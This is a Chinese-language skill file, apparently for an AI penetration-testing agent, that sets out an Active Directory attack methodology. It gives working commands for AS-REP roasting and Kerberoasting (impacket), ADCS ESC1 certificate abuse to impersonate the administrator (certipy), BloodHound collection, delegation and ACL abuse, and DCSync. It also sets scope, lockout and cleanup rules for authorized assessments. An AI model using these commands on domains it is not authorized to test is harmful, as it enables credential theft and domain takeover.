---
name: active-directory-attack
description: "目标存在 Windows 域环境、拿到域账号或内网 SMB/WinRM 可达时调用——域枚举、Kerberoast/AS-REP、委派、ADCS、DCSync、BloodHound 路径与 Exchange 攻击面。"
tags:
  cwe: [CWE-522, CWE-269, CWE-287]
  attack: [T1558.003, T1558.004, T1003.006, T1484, T1550.002]
  class: [active-directory, kerberos, domain, windows]
---

# 深度 Windows 域与活动目录（Active Directory）安全评估方法论

## 1. 域侦察与资产测绘（Low-Noise Enumeration）

### 1.1 域控制器与 DNS 服务定位
- **定位 DC**：`nltest /dsgetdc:DOMAIN_NAME` 或解析 DNS SRV 记录：
  ```bash
  nslookup -type=srv _ldap._tcp.dc._msdcs.DOMAIN_NAME
  ```
- **无凭据被动探测**：
  ```bash
  nxc smb <DC_IP> --gen-relay-list targets.txt
  nxc ldap <DC_IP> -u '' -p '' --naming-contexts
  ```
- **密码策略前置检查（防死锁红线）**：
  在执行任何凭据测试前，必须读取并记录域密码锁定策略：
  ```bash
  nxc smb <DC_IP> -u 'guest' -p '' --pass-pol
  # 或使用获取到的低权账号：
  net accounts /domain
  ```
  *重点关注*：`Lockout threshold`（锁定阈值，通常为 3-5 次）、`Lockout observation window`（计数重置时间）。

---

## 2. Kerberos 协议攻击面深度矩阵

### 2.1 AS-REP Roasting（无需预认证账号）
当用户对象的 `DONT_REQ_PREAUTH`（`0x00400000`）属性被设置时，任何人均可向 KDC 发送 AS-REQ 请求获取该用户的加密 TGT 响应包：
1. **枚举与获取 Hash**：
   ```bash
   impacket-GetNPUsers domain.local/ -usersfile users.txt -no-pass -dc-ip <DC_IP> -format hashcat -outputfile asrep.hashes
   ```
2. **离线解密**：使用 Hashcat 模块 `18200`（Kerberos 5 AS-REP etype 23）。

### 2.2 Kerberoasting（服务主体名称 SPN 提取）
任何有效域用户账号均可向 TGS 请求在注册了 SPN 的服务账号上下文中运行的票据：
1. **定向请求 SPN 票据**：
   ```bash
   impacket-GetUserSPNs domain.local/user:password -dc-ip <DC_IP> -request -outputfile kerberoast.hashes
   ```
2. **加密降级与离线破解**：
   - 优先探测支持 RC4-HMAC（etype 23）的服务账号，破解效率比 AES-256 高 100 倍以上。
   - Hashcat 模式：`13100`（etype 23）或 `19600` / `19700`（AES-128 / AES-256）。

### 2.3 票据伪造与防篡改机制
- **Golden Ticket (黄金票据)**：利用泄露的 `krbtgt` 账号 NTLM Hash 或 AES 密钥伪造任意权限的 TGT。
- **Silver Ticket (白银票据)**：利用目标服务账号的密钥伪造直接访问该服务的 TGS，不经过 DC 交互，隐蔽性极高。
- **Diamond Ticket**：先正常请求合法的 TGT，通过解密 PAC 并修改权限后再重新以合法 KDC 密钥签名，规避 Windows Server 2022+ 的 PAC 签名校验异常。

---

## 3. ADCS（证书服务）利用全景

### 3.1 ADCS 常见漏洞触发矩阵

活动目录证书服务（ADCS）的配置不当是域内最致命的权限提升途径之一：

| 脆弱性编号 | 核心触发配置 | 攻击路径与提权机理 |
|---|---|---|
| **ESC1** | 模板允许请求者指定 SAN (`ENROLLEE_SUPPLIES_SUBJECT`) + 具有客户端身份认证 EKU | 任何普通域用户均可在申请证书时将 SAN 设置为域管理员（Domain Admin），直接换取 DA 身份 TGT |
| **ESC2 / ESC3** | 模板具备 Any Purpose EKU 或 Certificate Request Agent EKU | 申请代理证书，代任意目标用户（如 DC 机号或域管）发起二级证书请求 |
| **ESC4** | 普通用户对证书模板具有写权限（`GenericAll` / `WriteDacl`） | 覆写模板属性，将原本安全的模板篡改使其具有 ESC1 特征后进行利用 |
| **ESC6** | CA 级别开启了 `EDITF_ATTRIBUTESUBJECTALTNAME2` 标志 | 无论模板本身如何配置，CA 允许在任何证书请求中通过扩展属性注入任意 SAN |
| **ESC8** | ADCS HTTP 证书注册端点（`/certsrv/`）未开启 EPA 与 NTLM 签名 | 通过强制认证触发机器（PetitPotam / SpoolSample）将 SMB 流量中继至 HTTP 端点获取机器证书 |
| **ESC13** | 证书模板包含由通用组（Universal Group）约束的发行策略 | 证书绑定目标特权组的 Object Identifier (OID)，通过证书认证自动获取特权组成员身份 |

### 3.2 ADCS 自动化审计与利用命令流
1. **模板脆弱性扫描**：
   ```bash
   certipy find -u 'user@domain.local' -p 'password' -dc-ip <DC_IP> -vulnerable -stdout
   ```
2. **ESC1 提权与票据换取**：
   ```bash
   certipy req -u 'user@domain.local' -p 'password' -ca 'CA-NAME' -template 'VulnerableTemplate' -upn 'administrator@domain.local' -out admin.pfx
   certipy auth -pfx admin.pfx -dc-ip <DC_IP>
   ```
   *输出产物*：成功导出目标管理员的 NT Hash，可直接用于 Pass-The-Hash。

---

## 4. 访问控制列表（ACL）与委派链利用

### 4.1 ACL 关键特权滥用
- **GenericAll / WriteDacl / WriteOwner on User**：
  - `ForceChangePassword`：强制重置目标用户密码。
  - `Shadow Credentials`：为目标用户注入 `msDS-KeyCredentialLink` 属性，通过 PKINIT 直接认证。
- **GenericAll on Group**：向特权组（如 `Enterprise Admins`、`Domain Admins`）直接追加当前低权用户。

### 4.2 委派攻击（Delegation Chains）
1. **非约束委派（Unconstrained Delegation）**：
   - 配置了非约束委派的机器在收到用户的服务请求时，用户 TGT 会被存入其 LSASS 内存中。
   - 使用 Rubeus 监控或强制管理员访问触发票据捕获。
2. **约束委派（Constrained Delegation）**：
   - 拥有 `msDS-AllowedToDelegateTo` 的账号可通过 `S4U2self` 生成用户模拟票据，再通过 `S4U2proxy` 向目标服务换取该用户的访问票据。
3. **基于资源的约束委派（RBCD）**：
   - 若对目标主机具有写入权限，向其 `msDS-AllowedToActOnBehalfOfOtherIdentity` 写入一个受控机器账号的 SID。
   - 受控机器账号发起 S4U2self/S4U2proxy 即可获得对目标主机的完全控制权。

---

## 5. BloodHound CE 图分析与最短攻击路径

1. **高效低噪数据采集**：
   ```bash
   SharpHound.exe -c DCOnly --Throttle 1000 --Jitter 20
   # 或使用 Python 采集器：
   bloodhound-python -u user -p password -d domain.local -dc <DC_IP> -c All --zip
   ```
2. **核心图遍历模式**：
   - `Find Shortest Paths to Domain Admins`
   - `Shortest Paths from Owned Principals`
   - `Find Principals with DCSync Rights`
3. **根据图分析建立攻击意图链**：
   - 将输出路径细化为原子动作（如：User A $\xrightarrow{GenericAll}$ Machine B $\xrightarrow{Unconstrained}$ DC $\xrightarrow{DCSync}$ Domain Dump）。

---

## 6. 审计红线与操作纪律

1. **绝对禁止域控写操作**：
   - 严禁在域控制器上添加新本地用户、修改默认 GPO 组策略或修改 `krbtgt` 密码。
2. **DCSync 与委派枚举（按 `task_scope` / `PostExPosture`）**：
   - 执行 `secretsdump` 进行 DCSync 验证时，依据 `task_scope` 与 `PostExPosture` 确定导出范围：常规最小证明可先定向验证高价值目标账号（如 `-just-dc-user Administrator` / `krbtgt`），在授权全量核验或完整域控接管证明时可执行全量 DCSync 与全量委派/ACL 枚举。
3. **横向移动与密码喷洒防锁定（动态锁定策略驱动）**：
   - 严禁对未知锁定策略的域执行盲目并发喷洒。单轮尝试次数与单账号喷洒间隔必须依据第 1.1 节实测得到的域 `Lockout threshold` 与 `Lockout observation window` 动态计算（例如每轮尝试严格低于 `lockoutThreshold`，轮次间隔大于 `lockoutObservationWindow` 并留出安全余量），而非固定写死单一等待时长。
   - 演练结束必须撤销所有添加的 ACL 授权与临时委派配置。
